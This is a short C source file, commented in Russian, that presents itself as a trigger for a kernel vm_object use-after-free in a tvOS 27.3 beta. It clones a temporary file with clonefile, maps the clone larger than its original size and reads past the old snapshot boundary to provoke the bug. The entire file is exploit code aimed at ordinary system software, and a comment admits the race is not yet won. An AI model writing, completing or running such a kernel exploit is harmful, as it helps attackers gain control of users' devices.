/* tvOS 27.3 beta (24K5286g) — vmo-snapshot UAF trigger.
 * Возвращает 0 при успехе, -1 если не выиграно. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/clonefile.h>

int trigger_vmo_snapshot(void) {
    char src[] = "/tmp/vmo_auto_src";
    char clone[] = "/tmp/vmo_auto_clone";
    unlink(src);
    unlink(clone);

    int fdsrc = open(src, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fdsrc < 0) return -1;
    ftruncate(fdsrc, 4 * 1024 * 1024);
    close(fdsrc);

    if (clonefile(src, clone, 0) != 0) {
        unlink(src);
        return -1;
    }

    int fdclone = open(clone, O_RDONLY);
    if (fdclone < 0) {
        unlink(src); unlink(clone);
        return -1;
    }
    void *map = mmap(NULL, 8 * 1024 * 1024, PROT_READ, MAP_SHARED, fdclone, 0);
    if (map == MAP_FAILED) {
        close(fdclone);
        unlink(src); unlink(clone);
        return -1;
    }

    /* Читаем за старый размер снапшота — триггерим vm_object UAF */
    volatile uint8_t probe = *(volatile uint8_t *)((char *)map + 6 * 1024 * 1024);
    (void)probe;

    munmap(map, 8 * 1024 * 1024);
    close(fdclone);
    unlink(src);
    unlink(clone);

    return -1; /* не выиграно без итерации на устройстве */
}